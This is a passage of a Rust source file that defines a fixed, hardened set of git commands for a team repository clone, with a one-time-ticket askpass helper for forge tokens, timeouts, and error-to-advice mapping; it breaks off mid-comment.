//! The team repository's `git` commands (docs/design/KNOWLEDGE-CORE-2.md §5.2 "Git hygiene",
//! §5.5; audit F13). The command set and its flags: TK0, FROZEN; running them, `init`, `join`,
//! the clone size check and the object-store reads: TK2.
//!
//! Every command here, like every read of the **code** repository, is built by
//! `hae_knowledge::safe_git` (T49-001). The team clone's commands need the person's own
//! credentials, so they run in its team scope (the person's environment, of their global git config
//! the network settings only, no system config, no repository key that names a program; T134-005),
//! plus the flags below; readers take
//! file contents from the object store (`git show HEAD:<path>`), never from the working tree.

use hae_knowledge::safe_git::Scope;

/// Before the subcommand on every team-clone call. `file` is allowed besides `https` and `ssh`
/// (TK0 amendment: a remote the person names may be a local path, and every test uses `file://`
/// repositories; submodules are off, so a hostile repository cannot reach another protocol).
pub const GIT_FLAGS: &[&str] = &[
    "--no-pager",
    "-c",
    "core.symlinks=false",
    "-c",
    "submodule.recurse=false",
    "-c",
    "protocol.allow=never",
    "-c",
    "protocol.https.allow=always",
    "-c",
    "protocol.ssh.allow=always",
    "-c",
    "protocol.file.allow=always",
];
/// Set on every team-clone call (the rest of the environment is the user's).
pub const GIT_ENV: &[(&str, &str)] = &[("GIT_TERMINAL_PROMPT", "0")];
/// How long a finished git's output may stay open (T88-001): see [`run`].
const PIPE_DRAIN: std::time::Duration = std::time::Duration::from_secs(10);
/// The fetch's deadline (§5.5): offline is not an error.
pub const FETCH_DEADLINE_SECS: u64 = 5;
/// A sync's time budget (T10); the rest waits for the next sync.
pub const SYNC_BUDGET_SECS: u64 = 30;
/// Retries of a push on a non-fast-forward before the packet stays in the outbox (§5.2).
pub const PUSH_RETRIES: u32 = 3;
/// The only branch Haecceity reads.
pub const REMOTE: &str = "origin";

/// The fixed command set: nothing else runs in the team clone.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Git {
    /// A clone of the default branch only.
    Clone {
        remote: String,
        dir: String,
    },
    Fetch,
    /// `merge --ff-only origin/<branch>`: a rewritten history is refused (T9).
    MergeFfOnly {
        branch: String,
    },
    /// `rebase origin/<branch>` of the person's own commits before a push.
    Rebase {
        branch: String,
    },
    Push {
        branch: String,
    },
    Add {
        paths: Vec<String>,
    },
    Commit {
        message: String,
    },
    /// `show <rev>:<path>`: a file's bytes from the object store.
    Show {
        rev: String,
        path: String,
    },
    /// `cat-file -s <rev>:<path>`: a blob's size in bytes, without reading it (T59-007).
    BlobSize {
        rev: String,
        path: String,
    },
    /// `cat-file --batch`: many files' bytes from the object store in one process (TK6: a sync
    /// read two `show`s per packet, 33 ms each); the `<rev>:<path>` lines go on its stdin.
    CatFileBatch,
    /// `diff --name-only <from> <to>`: what changed since the last applied commit.
    DiffNames {
        from: String,
        to: String,
    },
    /// `ls-tree -r --name-only <rev>`: every file, for a rebuild.
    LsTree {
        rev: String,
    },
    /// `ls-tree -r <rev>`: every file with its blob id (T48A: which version of a file the head
    /// holds, to find the commit that introduced it).
    LsTreeBlobs {
        rev: String,
    },
    /// `log --topo-order --raw` of `<rev>` (T48A): the commit graph and every file version, the
    /// order a signer cannot choose (`build::History`). Merges list only what differs from every
    /// parent (`--diff-merges=c`).
    Log {
        rev: String,
    },
    /// `merge-base --is-ancestor <a> <b>`: succeeds when `a` is `b` or one of its ancestors.
    IsAncestor {
        a: String,
        b: String,
    },
    /// `rev-parse <rev>`.
    RevParse {
        rev: String,
    },
    /// `symbolic-ref --short refs/remotes/origin/HEAD`: the default branch.
    DefaultBranch,
    /// `reset --hard --no-recurse-submodules <rev>`: drops a commit whose push failed, so the
    /// clone never holds unpushed work (TK2 amendment, approved by the coordinator). [`run`]
    /// refuses it outside a team clone and for any `rev` but a full hex sha or
    /// `origin/<default branch>`.
    ResetHard {
        rev: String,
    },
    /// `ls-remote --heads <remote>` (0.3.1 GT4, additive): `hae forge check --repo` asks whether
    /// git reaches the repository with the same sign-in, flags and askpass as the team clone.
    /// Runs in a folder the caller names, never a repository.
    LsRemote {
        remote: String,
    },
    /// TS1 (V0.3.1 §12.5), additive: `clone --depth 1 --single-branch --no-checkout` of the
    /// default branch into a temporary folder, only to read the roster a repository holds before
    /// the person starts or joins a team there ([`probe`]).
    ProbeClone {
        remote: String,
        dir: String,
        /// Bytes the clone may write before it is killed (T59-007).
        max: u64,
    },
}

impl Git {
    /// The full argument list after `git`: [`GIT_FLAGS`] then the subcommand.
    pub fn args(&self) -> Vec<String> {
        let mut out: Vec<String> = GIT_FLAGS.iter().map(|s| (*s).to_owned()).collect();
        let own = |v: &[&str]| v.iter().map(|s| (*s).to_owned()).collect::<Vec<_>>();
        out.extend(match self {
            Git::Clone { remote, dir } => {
                let mut v = own(&["clone", "--single-branch", "--no-recurse-submodules", "--"]);
                v.extend([remote.clone(), dir.clone()]);
                v
            }
            Git::Fetch => own(&["fetch", "--no-recurse-submodules", "--no-tags", REMOTE]),
            Git::MergeFfOnly { branch } => {
                let mut v = own(&["merge", "--ff-only", "--no-edit"]);
                v.push(format!("{REMOTE}/{branch}"));
                v
            }
            Git::Rebase { branch } => {
                let mut v = own(&["rebase"]);
                v.push(format!("{REMOTE}/{branch}"));
                v
            }
            Git::Push { branch } => {
                let mut v = own(&["push", "--no-recurse-submodules", REMOTE]);
                v.push(format!("HEAD:refs/heads/{branch}"));
                v
            }
            Git::Add { paths } => {
                let mut v = own(&["add", "--"]);
                v.extend(paths.iter().cloned());
                v
            }
            Git::Commit { message } => {
                let mut v = own(&["commit", "--no-verify", "--no-gpg-sign", "-m"]);
                v.push(message.clone());
                v
            }
            Git::Show { rev, path } => vec!["show".into(), format!("{rev}:{path}")],
            Git::BlobSize { rev, path } => {
                vec!["cat-file".into(), "-s".into(), format!("{rev}:{path}")]
            }
            Git::CatFileBatch => own(&["cat-file", "--batch"]),
            Git::DiffNames { from, to } => {
                let mut v = own(&["diff", "--name-only", "--no-renames"]);
                v.extend([from.clone(), to.clone(), "--".into()]);
                v
            }
            Git::LsTree { rev } => {
                let mut v = own(&["ls-tree", "-r", "--name-only"]);
                v.push(rev.clone());
                v
            }
            Git::LsTreeBlobs { rev } => {
                let mut v = own(&["ls-tree", "-r"]);
                v.push(rev.clone());
                v
            }
            Git::Log { rev } => {
                let mut v = own(&[
                    "log",
                    "--topo-order",
                    "--root",
                    "--raw",
                    "--no-abbrev",
                    "--no-renames",
                    "--diff-merges=c",
                    "--format=%x00%H %P",
                    "--end-of-options",
                ]);
                v.extend([rev.clone(), "--".into()]);
                v
            }
            Git::IsAncestor { a, b } => {
                let mut v = own(&["merge-base", "--is-ancestor", "--end-of-options"]);
                v.extend([a.clone(), b.clone()]);
                v
            }
            Git::RevParse { rev } => {
                let mut v = own(&["rev-parse", "--verify", "--end-of-options"]);
                v.push(rev.clone());
                v
            }
            Git::DefaultBranch => own(&["symbolic-ref", "--short", "refs/remotes/origin/HEAD"]),
            Git::ResetHard { rev } => {
                let mut v = own(&["reset", "--hard", "--no-recurse-submodules"]);
                v.push(rev.clone());
                v
            }
            Git::LsRemote { remote } => {
                let mut v = own(&["ls-remote", "--heads", "--"]);
                v.push(remote.clone());
                v
            }
            Git::ProbeClone { remote, dir, .. } => {
                let mut v = own(&[
                    "clone",
                    "--depth",
                    "1",
                    "--single-branch",
                    "--no-checkout",
                    "--no-recurse-submodules",
                    "--",
                ]);
                v.extend([remote.clone(), dir.clone()]);
                v
            }
        });
        out
    }
}

/// The fixed author of every team-clone commit (TK2 deviation): the signature names who wrote a
/// file, git's author line is free text anyone can set, and the person's own email in a shared
/// repository would undo the email hash pseudonym of §3.5. Git's commit time is still stamped.
pub const COMMIT_AUTHOR: (&str, &str) = ("hae", "hae@users.noreply.invalid");

/// Every team-clone command starts here: `hae_knowledge::safe_git` in a team scope (of the
/// person's global config the network settings only, no system config, refused when the clone's own
/// config names a program, every fixed-name program key overridden; T49-001, T134-005).
fn git_command(dir: &std::path::Path, scope: Scope) -> crate::Result<std::process::Command> {
    hae_knowledge::safe_git::command(dir, scope, &[]).map_err(|e| refuse(&e))
}

/// T134-005: whether `git` talks to its remote over `https`, the person's `url.<base>.insteadOf`
/// applied, as git itself says. Only then is there a prompt for the sign-in to answer; over `ssh`
/// or to a local repository git runs programs that hae did not choose, so it runs without it.
fn over_https(cwd: &std::path::Path, git: &Git) -> crate::Result<bool> {
    let ask: &[&str] = match git {
        Git::Clone { remote, .. } | Git::ProbeClone { remote, .. } | Git::LsRemote { remote } => {
            &["ls-remote", "--get-url", "--", remote]
        }
        Git::Fetch => &["ls-remote", "--get-url", REMOTE],
        Git::Push { .. } => &["remote", "get-url", "--push", REMOTE],
        _ => return Ok(false),
    };
    let out = (git_command(cwd, Scope::TeamRemote)?.args(ask).output())
        .map_err(|e| crate::TeamError::Git(format!("cannot run git: {e}")))?;
    Ok(out.stdout.starts_with(b"https://"))
}

/// Haecceity as its own `GIT_ASKPASS` for the team clone's network commands (§5.2, audit F13):
/// set by the binary when the team's remote is `https` and `hae forge login` (or the
/// person's `forge.<host>.token_env`) holds a token for its host. Only `clone`, `fetch` and
/// `push` see it, in their own environment; the token itself is never in an argument, an
/// environment variable, a log or the clone's config: the helper process reads it again from
/// the person's sign-in when git asks.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Askpass {
    /// The `hae` binary; `None` without a usable sign-in (git then gets the host's root only,
    /// T58-004).
    pub program: Option<std::path::PathBuf>,
    /// The forge host whose token answers (a prompt for any other host gets nothing).
    pub host: String,
    /// Where each git run's one-time ticket is kept (`<data_dir>/forge-auth/askpass`, out of
    /// the tools' reach, MC6).
    pub tickets: Option<std::path::PathBuf>,
    /// `forge.<host>.ca_file` (0.3.1 GT4): given to git as `GIT_SSL_CAINFO`, which replaces its
    /// bundle; right here, where the child talks to that one host only.
    pub ca_file: Option<std::path::PathBuf>,
    /// The host is opted in (`allow_private`): git connects directly, as the HTTP client does,
    /// never through a proxy variable (T58-005).
    pub direct: bool,
}

/// Set on git's environment with the host; the binary enters askpass mode when it sees it.
pub const ASKPASS_ENV: &str = "HAE_GIT_ASKPASS";

/// Set on git's environment with the run's one-time ticket (T48-016): the binary answers only
/// a caller that holds a live ticket for the host, which only that git process was given.
pub const ASKPASS_TICKET_ENV: &str = "HAE_GIT_ASKPASS_TICKET";

/// A one-time askpass ticket (T48-016): a random secret given to one git process alone, and a
/// 0600 file named by its hash (so listing the folder does not reveal it) holding the host. The
/// file is removed when the ticket drops, after git exits.
pub struct Ticket {
    /// The secret git gets in [`ASKPASS_TICKET_ENV`].
    pub secret: String,
    file: std::path::PathBuf,
}

impl Drop for Ticket {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.file);
    }
}

fn ticket_file(dir: &std::path::Path, secret: &str) -> std::path::PathBuf {
    use sha2::{Digest, Sha256};
    dir.join(format!("{:x}", Sha256::digest(secret.as_bytes())))
}

/// A new ticket for `host` in `dir`.
pub fn issue_ticket(dir: &std::path::Path, host: &str) -> std::io::Result<Ticket> {
    use std::io::Write;
    std::fs::create_dir_all(dir)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(dir, std::fs::Permissions::from_mode(0o700))?;
    }
    let mut bytes = [0u8; 32];
    getrandom::fill(&mut bytes).map_err(std::io::Error::other)?;
    let secret: String = bytes.iter().map(|b| format!("{b:02x}")).collect();
    let file = ticket_file(dir, &secret);
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut options, 0o600);
    options.open(&file)?.write_all(host.as_bytes())?;
    Ok(Ticket { secret, file })
}

/// `secret` is a live ticket for `host` in `dir`.
pub fn ticket_valid(dir: &std::path::Path, secret: &str, host: &str) -> bool {
    secret.len() == 64
        && secret.bytes().all(|b| b.is_ascii_hexdigit())
        && std::fs::read_to_string(ticket_file(dir, secret)).is_ok_and(|h| h == host)
}

static ASKPASS: std::sync::RwLock<Option<Askpass>> = std::sync::RwLock::new(None);

/// The helper for this process's team-clone commands (`None`: the person's own git
/// credentials only).
pub fn set_askpass(askpass: Option<Askpass>) {
    if let Ok(mut slot) = ASKPASS.write() {
        *slot = askpass;
    }
}

/// The helper's answer to git's `prompt` for `host`: `x-access-token` as the user name and the
/// token as the password, only when the prompt names `https://` and exactly `host`.
pub fn askpass_answer(prompt: &str, host: &str, token: &str) -> Option<String> {
    let url = prompt.split('\'').nth(1)?;
    let rest = url.strip_prefix("https://")?;
    let authority = rest.split('/').next()?;
    let named = authority.rsplit('@').next()?;
    if !named.eq_ignore_ascii_case(host) {
        return None;
    }
    if prompt.starts_with("Username") {
        Some("x-access-token".to_owned())
    } else if prompt.starts_with("Password") {
        Some(token.to_owned())
    } else {
        None
    }
}

/// Run one command in `dir` (the clone; `None` for `clone`), with [`GIT_ENV`], a deadline and
/// stderr scrubbed into [`crate::TeamError::Git`]. `ResetHard` runs only inside a team clone
/// (`…/team/<16 hex>/repo` with its own `.git`) and only to a full hex sha or
/// `origin/<default branch>`; anything else is refused before git runs.
pub fn run(dir: Option<&std::path::Path>, git: &Git, deadline_secs: u64) -> crate::Result<Vec<u8>> {
    use std::io::Read;
    use std::time::{Duration, Instant};
    if let Git::ResetHard { rev } = git {
        let dir = dir.ok_or_else(|| refuse("reset needs the team clone"))?;
        if !is_team_clone(dir) {
            return Err(refuse("reset runs only inside a team clone"));
        }
        let sha = rev.len() >= 40 && rev.chars().all(|c| c.is_ascii_hexdigit());
        if !sha {
            let branch = default_branch(dir)?;
            if *rev != format!("{REMOTE}/{branch}") {
                return Err(refuse("reset only to a commit id or the default branch"));
            }
        }
    }
    // `clone` runs in the folder that will hold the clone (never the process's own folder: a
    // project whose config git would read on the way).
    let cwd = match (dir, git) {
        (Some(dir), _) => dir.to_path_buf(),
        (None, Git::Clone { dir, .. } | Git::ProbeClone { dir, .. }) => std::path::Path::new(dir)
            .parent()
            .map(std::path::Path::to_path_buf)
            .ok_or_else(|| refuse("a clone needs a folder"))?,
        (None, _) => return Err(refuse("git needs the team clone")),
    };
    let askpass = ASKPASS.read().ok().and_then(|a| a.clone());
    let network = matches!(
        git,
        Git::Clone { .. }
            | Git::Fetch
            | Git::Push { .. }
            | Git::LsRemote { .. }
            | Git::ProbeClone { .. }
    );
    let askpass = askpass.filter(|_| network);
    let signed_in = askpass.as_ref().is_some_and(|a| a.program.is_some()) && over_https(&cwd, git)?;
    let scope = match signed_in {
        true => Scope::TeamSignedIn,
        false if network => Scope::TeamRemote,
        false => Scope::Team,
    };
    let mut command = git_command(&cwd, scope)?;
    // Held until git exits: the ticket's file goes with it.
    let mut _ticket = None;
    let mut host = None;
    if let Some(a) = askpass {
        if signed_in && let (Some(program), Some(tickets)) = (&a.program, &a.tickets) {
            let ticket = issue_ticket(tickets, &a.host)
                .map_err(|e| crate::TeamError::Git(format!("cannot prepare git's sign-in: {e}")))?;
            command
                .env("GIT_ASKPASS", program)
                .env(ASKPASS_ENV, &a.host)
                .env(ASKPASS_TICKET_ENV, &ticket.secret);
            _ticket = Some(ticket);
        }
        if let Some(ca) = &a.ca_file {
            command.env("GIT_SSL_CAINFO", ca);
        }
        if a.direct {
            let name = a.host.rsplit_once(':').map_or(a.host.as_str(), |(n, _)| n);
            for var in ["NO_PROXY", "no_proxy"] {
                let mine = std::env::var(var).unwrap_or_default();
                command.env(var, format!("{mine},{name}"));
            }
        }
        host = Some(a.host);
    }
    command
        .args(git.args())
        .envs(GIT_ENV.iter().copied())
        .env("GIT_AUTHOR_NAME", COMMIT_AUTHOR.0)
        .env("GIT_AUTHOR_EMAIL", COMMIT_AUTHOR.1)
        .env("GIT_COMMITTER_NAME", COMMIT_AUTHOR.0)
        .env("GIT_COMMITTER_EMAIL", COMMIT_AUTHOR.1);
    let mut child = command
        .spawn()
        .map_err(|e| crate::TeamError::Git(format!("cannot run git: {e}")))?;
    let pipe = |p: Option<Box<dyn Read + Send>>| {
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let mut buf = Vec::new();
            if let Some(mut p) = p {
                let _ = p.read_to_end(&mut buf);
            }
            let _ = tx.send(buf);
        });
        rx
    };
    let stdout = pipe(child.stdout.take().map(|p| Box::new(p) as _));
    let stderr = pipe(child.stderr.take().map(|p| Box::new(p) as _));
    let start = Instant::now();
    let status = loop {
        match child.try_wait() {
            Ok(Some(status)) => break status,
            Ok(None) if start.elapsed() < Duration::from_secs(deadline_secs) => {
                std::thread::sleep(Duration::from_millis(10));
                // T59-007: the probe clone's bytes are capped, whatever size the forge reported.
                if let Git::ProbeClone { dir, max, .. } = git
                    && folder_bytes(std::path::Path::new(dir)) > *max
                {
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(crate::TeamError::Git(
                        "the repository's head is larger than a look reads".into(),
                    ));
                }
            }
            Ok(None) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(crate::TeamError::Git(format!(
                    "{} did not finish in {deadline_secs} s",
                    git.name()
                )));
            }
            Err(e) => return Err(crate::TeamError::Git(format!("cannot run git: {e}"))),
        }
    };
    // T88-001: git has exited, but a helper it started may still hold its output open; that
    // wait is bounded too.
    let drained = |rx: std::sync::mpsc::Receiver<Vec<u8>>| {
        rx.recv_timeout(PIPE_DRAIN).map_err(|_| {
            crate::TeamError::Git(format!(
                "{} left its output open {PIPE_DRAIN:?} after it finished",
                git.name()
            ))
        })
    };
    let (stdout, stderr) = (drained(stdout)?, drained(stderr)?);
    if !status.success() {
        let stderr = String::from_utf8_lossy(&stderr);
        // The line that says why (`! [rejected]`, `fatal:`, `error:`), else the first.
        let said = |l: &&str| {
            let l = l.trim_start();
            l.starts_with('!') || l.starts_with("fatal:") || l.starts_with("error:")
        };
        let host = host.or_else(|| dir.and_then(remote_host));
        if let Some(why) = network_failure(&stderr, host.as_deref()) {
            return Err(crate::TeamError::Network {
                git: git.name(),
                why,
            });
        }
        let first = (stderr.lines().find(said))
            .or_else(|| stderr.lines().find(|l| !l.trim().is_empty()))
            .unwrap_or("failed");
        return Err(crate::TeamError::Git(format!(
            "{}: {}",
            git.name(),
            hae_protocol::text::scrub(first.trim(), &[])
        )));
    }
    Ok(stdout)
}

/// The cause in a [`crate::TeamError::Network`] failure, when a fetch failed for one the person
/// must fix; `None` for a plain connection failure (offline) or git's own line (T58-010).
pub fn fetch_reason(e: &crate::TeamError) -> Option<String> {
    match e {
        crate::TeamError::Network {
            git: "git fetch",
            why,
        } => Some(why.to_string()),
        _ => None,
    }
}

/// What the person must do about a network failure: the kind chooses one of the fixed sentences
/// of [`Why`]'s `Display`, and only this person's own host and a forge's scope names (`[a-z:,_]`)
/// fill it. The forge's words are never shown as advice (T58-010).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Why {
    /// A certificate git does not trust (`None`: the host is not known here).
    Certificate(Option<String>),
    Redirect(Option<String>),
    SignIn(Option<String>),
    NotFound,
    /// The scope the forge asked for (`required=[…]`).
    Scope(String),
}

impl std::fmt::Display for Why {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Certificate(Some(host)) => write!(
                f,
                "git does not trust {host}'s certificate: choose its certificate in the web page \
                 (Settings › Team and forges › {host}), or git config --global \
                 http.https://{host}/.sslCAInfo <root.pem>"
            ),
            Self::Certificate(None) => f.write_str(
                "git does not trust the forge's certificate: choose it in the web page (Settings › Team and forges)",
            ),
            Self::Redirect(Some(host)) => {
                write!(f, "{host} answered a redirect; redirects are not followed")
            }
            Self::Redirect(None) => {
                f.write_str("the forge answered a redirect; redirects are not followed")
            }
            Self::SignIn(Some(host)) => {
                write!(
                    f,
                    "needs sign-in (web page: Settings › Team and forges › {host}, or hae forge login {host})"
                )
            }
            Self::SignIn(None) => f.write_str("needs sign-in (web page: Settings › Team and forges, or hae forge login)"),
            Self::NotFound => f.write_str("not found"),
            Self::Scope(scope) => write!(
                f,
                "the token lacks scope {scope}; sign in again or use a token that has it"
            ),
        }
    }
}

/// What to do about a git failure over HTTPS that git's own line does not say (0.3.1 GT4): a
/// certificate git does not trust (never `http.sslVerify=false`), and a token without the scope
/// the forge asked for (Gitea's text, shown by git as a `remote:` line).
fn network_failure(stderr: &str, host: Option<&str>) -> Option<Why> {
    let host = host.map(hae_protocol::visible);
    if stderr.contains("SSL certificate problem")
        || stderr.contains("unable to get local issuer certificate")
        // git built on GnuTLS (Debian, Ubuntu) words the same refusal differently
        || stderr.contains("server certificate verification failed")
    {
        return Some(Why::Certificate(host));
    }
    if stderr.contains("redirect") || stderr.contains("returned error: 30") {
        return Some(Why::Redirect(host));
    }
    if stderr.contains("Authentication failed") || stderr.contains("error: 401") {
        return Some(Why::SignIn(host));
    }
    if (stderr.contains("repository") && stderr.contains("not found"))
        || stderr.contains("error: 404")
    {
        return Some(Why::NotFound);
    }
    let scope = stderr.split("required=[").nth(1)?.split(']').next()?;
    let names = scope
        .bytes()
        .all(|b| b.is_ascii_lowercase() || matches!(b, b':' | b',' | b'_'));
    (!scope.is_empty() && scope.len() <= 64 && names).then(|| Why::Scope(scope.to_owned()))
}

/// The host of the clone's `origin` when it is `https`: the host a certificate or sign-in advice
/// names when the askpass does not carry one (T58-013).
fn remote_host(dir: &std::path::Path) -> Option<String> {
    let out = git_command(dir, Scope::Team)
        .ok()?
        .args(["config", "--get", "remote.origin.url"])
        .output()
        .ok()?;
    let url = String::from_utf8(out.stdout).ok()?;
    let rest = url.trim().strip_prefix("https://")?;
    let authority = rest.split('/').next()?;
    let host = authority.rsplit('@').next()?;
    (!host.is_empty()).then(|| host.to_owned())
}

fn refuse(why: &str) -> crate::TeamError {
    crate::TeamError::Git(format!("refused: {why}"))
}

/// `dir` is a clone Haecceity made: canonically `…/team/<16 hex>/repo`, holding its own `.git`
/// folder (not a file pointing elsewhere).
fn is_team_clone(dir: &std::path::Path) -> bool {
    let Ok(dir) = dir.canonicalize() else {
        return false;
    };
    let names: Vec<&str> = (dir.components().rev().take(3))
        .filter_map(|c| c.as_os_str().to_str())
        .collect();
    matches!(names.as_slice(), ["repo", hash, "team"]
        if hash.len() == 16 && hash.chars().all(|c| c.is_ascii_hexdigit()))
        && dir.join(".git").is_dir()
}

impl Git {
    /// The subcommand's name, for messages (never the arguments: a remote may hold a token).
    pub fn name(&self) -> &'static str {
        match self {
            Git::Clone { .. } | Git::ProbeClone { .. } => "git clone",
            Git::Fetch => "git fetch",
            Git::MergeFfOnly { .. } => "git merge --ff-only",
            Git::Rebase { .. } => "git rebase",
            Git::Push { .. } => "git push",
            Git::Add { .. } => "git add",
            Git::Commit { .. } => "git commit",
            Git::Show { .. } => "git show",
            Git::CatFileBatch | Git::BlobSize { .. } => "git cat-file",
            Git::DiffNames { .. } => "git diff",
            Git::LsTree { .. } | Git::LsTreeBlobs { .. } => "git ls-tree",
            Git::Log { .. } => "git log",
            Git::IsAncestor { .. } => "git merge-base",
            Git::RevParse { .. } => "git rev-parse",
            Git::DefaultBranch => "git symbolic-ref",
            Git::ResetHard { .. } => "git reset",
            Git::LsRemote { .. } => "git ls-remote",
        }
    }
}

/// Local git work is fast; only the network has [`FETCH_DEADLINE_SECS`] (push and clone get the
/// sync budget).
pub const LOCAL_DEADLINE_SECS: u64 = 10;

/// The default branch of the clone (`origin/HEAD`), else the branch recorded at init or join.
pub fn default_branch(clone: &std::path::Path) -> crate::Result<String> {
    if let Ok(out) = run(Some(clone), &Git::DefaultBranch, LOCAL_DEADLINE_SECS) {
        let name = String::from_utf8_lossy(&out).trim().to_owned();
        if let Some(branch) = name.strip_prefix("origin/") {
            return Ok(branch.to_owned());
        }
    }
    let state = crate::state::State::load_at(&clone.with_file_name("state.json"))?;
    Ok(state.branch.unwrap_or_else(|| INIT_BRANCH.to_owned()))
}

/// The branch `init` creates in an empty repository.
pub const INIT_BRANCH: &str = "main";

/// `git rev-parse <rev>` as text.
pub fn rev_parse(clone: &std::path::Path, rev: &str) -> crate::Result<String> {
    let out = run(
        Some(clone),
        &Git::RevParse { rev: rev.into() },
        LOCAL_DEADLINE_SECS,
    )?;
    Ok(String::from_utf8_lossy(&out).trim().to_owned())
}

/// A file's bytes at `rev`, from the object store (never the working tree; audit F13).
pub fn show(clone: &std::path::Path, rev: &str, path: &str) -> crate::Result<Vec<u8>> {
    run(
        Some(clone),
        &Git::Show {
            rev: rev.into(),
            path: path.into(),
        },
        LOCAL_DEADLINE_SECS,
    )
}

/// The bytes of `paths` at `rev` from the object store, with one `git cat-file --batch` (the
/// same flags, environment and deadline as [`run`]); a path that is not a blob there is absent.
pub fn show_many(
    clone: &std::path::Path,
    rev: &str,
    paths: &[String],
) -> crate::Result<std::collections::HashMap<String, Vec<u8>>> {
    let names: Vec<String> = paths.iter().map(|p| format!("{rev}:{p}")).collect();
    let found = cat_many(clone, &names)?;
    Ok(paths
        .iter()
        .zip(names)
        .filter_map(|(p, n)| found.get(&n).map(|b| (p.clone(), b.clone())))
        .collect())
}

/// The bytes of each object `names` (`<rev>:<path>`) names, with one `git cat-file --batch`
/// (the same flags, environment and deadline as [`run`]); a name that is not a blob is absent.
pub(crate) fn cat_many(
    clone: &std::path::Path,
    paths: &[String],
) -> crate::Result<std::collections::HashMap<String, Vec<u8>>> {
    Ok(cat_many_ids(clone, paths)?
        .into_iter()
        .map(|(name, (_, bytes))| (name, bytes))
        .collect())
}

/// [`cat_many`] with each blob's object id (T48A: a signed record is known by its bytes).
pub(crate) fn cat_many_ids(
    clone: &std::path::Path,
    paths: &[String],
) -> crate::Result<std::collections::HashMap<String, (String, Vec<u8>)>> {
    use std::io::{Read, Write};
    use std::process::Stdio;
    let mut out = std::collections::HashMap::new();
    if paths.is_empty() {
        return Ok(out);
    }
    let mut command = git_command(clone, Scope::Team)?;
    let mut child = command
        .args(Git::CatFileBatch.args())
        .envs(GIT_ENV.iter().copied())
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|e| crate::TeamError::Git(format!("cannot run git: {e}")))?;
    let mut input = String::new();
    for p in paths {
        // a path with a newline cannot be asked for on one line: read it with `show`
        if !p.contains('\n') {
            input.push_str(p);
            input.push('\n');
        }
    }
    let mut stdin = child.stdin.take().expect("piped");
    let writer = std::thread::spawn(move || {
        let _ = stdin.write_all(input.as_bytes());
    });
    let mut stdout = child.stdout.take().expect("piped");
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = stdout.read_to_end(&mut buf);
        let _ = tx.send(buf);
    });
    let start = std::time::Instant::now();
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if start.elapsed().as_secs() < SYNC_BUDGET_SECS => {
                std::thread::sleep(std::time::Duration::from_millis(5));
            }
            _ => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(crate::TeamError::Git("git cat-file did not finish".into()));
            }
        }
    }
    // The writer ends at once: cat-file has exited, so its stdin has no reader left. T88-001: the
    // output is bounded the same way as in [`run`].
    let _ = writer.join();
    let buf = rx.recv_timeout(PIPE_DRAIN).map_err(|_| {
        crate::TeamError::Git("git cat-file left its output open after it finished".into())
    })?;
    let mut at = 0;
    for p in paths.iter().filter(|p| !p.contains('\n')) {
        let Some(end) = buf[at..].iter().position(|b| *b == b'\n') else {
            break;
        };
        let head = String::from_utf8_lossy(&buf[at..at + end]).into_owned();
        at += end + 1;
        let mut words = head.rsplitn(3, ' ');
        let (size, kind, oid) = (words.next(), words.next(), words.next());
        if head.ends_with(" missing") || head.ends_with(" ambiguous") {
            continue;
        }
        let Some(size) = size.and_then(|s| s.parse::<usize>().ok()) else {
            break;
        };
        if at + size > buf.len() {
            break;
        }
        if kind == Some("blob") {
            let oid = oid.unwrap_or_default().to_owned();
            out.insert(p.clone(), (oid, buf[at..at + size].to_vec()));
        }
        at += size + 1;
    }
    Ok(out)
}

/// Every file at `rev` (regular blobs and links alike: a link's target text is never followed,
/// readers only `show` blobs).
pub fn ls_tree(clone: &std::path::Path, rev: &str) -> crate::Result<Vec<String>> {
    let out = run(
        Some(clone),
        &Git::LsTree { rev: rev.into() },
        LOCAL_DEADLINE_SECS,
    )?;
    Ok(lines(&out))
}

/// Every file at `rev` with its blob id.
pub(crate) fn ls_tree_blobs(
    clone: &std::path::Path,
    rev: &str,
) -> crate::Result<std::collections::HashMap<String, String>> {
    let out = run(
        Some(clone),
        &Git::LsTreeBlobs { rev: rev.into() },
        LOCAL_DEADLINE_SECS,
    )?;
    // `<mode> SP <type> SP <object> TAB <file>`
    Ok(lines(&out)
        .into_iter()
        .filter_map(|l| {
            let (meta, path) = l.split_once('\t')?;
            let mut words = meta.split(' ');
            let (_, kind, blob) = (words.next()?, words.next()?, words.next()?);
            (kind == "blob").then(|| (path.to_owned(), blob.to_owned()))
        })
        .collect())
}

/// `a` is `b` or one of its ancestors.
pub(crate) fn is_ancestor(clone: &std::path::Path, a: &str, b: &str) -> bool {
    let (a, b) = (a.into(), b.into());
    run(Some(clone), &Git::IsAncestor { a, b }, LOCAL_DEADLINE_SECS).is_ok()
}

/// [`Git::Log`]'s output at `rev`.
pub(crate) fn log(clone: &std::path::Path, rev: &str) -> crate::Result<Vec<u8>> {
    run(Some(clone), &Git::Log { rev: rev.into() }, SYNC_BUDGET_SECS)
}

fn lines(out: &[u8]) -> Vec<String> {
    String::from_utf8_lossy(out)
        .lines()
        .filter(|l| !l.is_empty())
        .map(str::to_owned)
        .collect()
}

/// Paths changed between two commits.
pub fn diff_names(clone: &std::path::Path, from: &str, to: &str) -> crate::Result<Vec<String>> {
    let out = run(
        Some(clone),
        &Git::DiffNames {
            from: from.into(),
            to: to.into(),
        },
        LOCAL_DEADLINE_SECS,
    )?;
    Ok(lines(&out))
}

/// A clone the forge reports above `max_mib` is refused before `clone` runs (audit F13). The
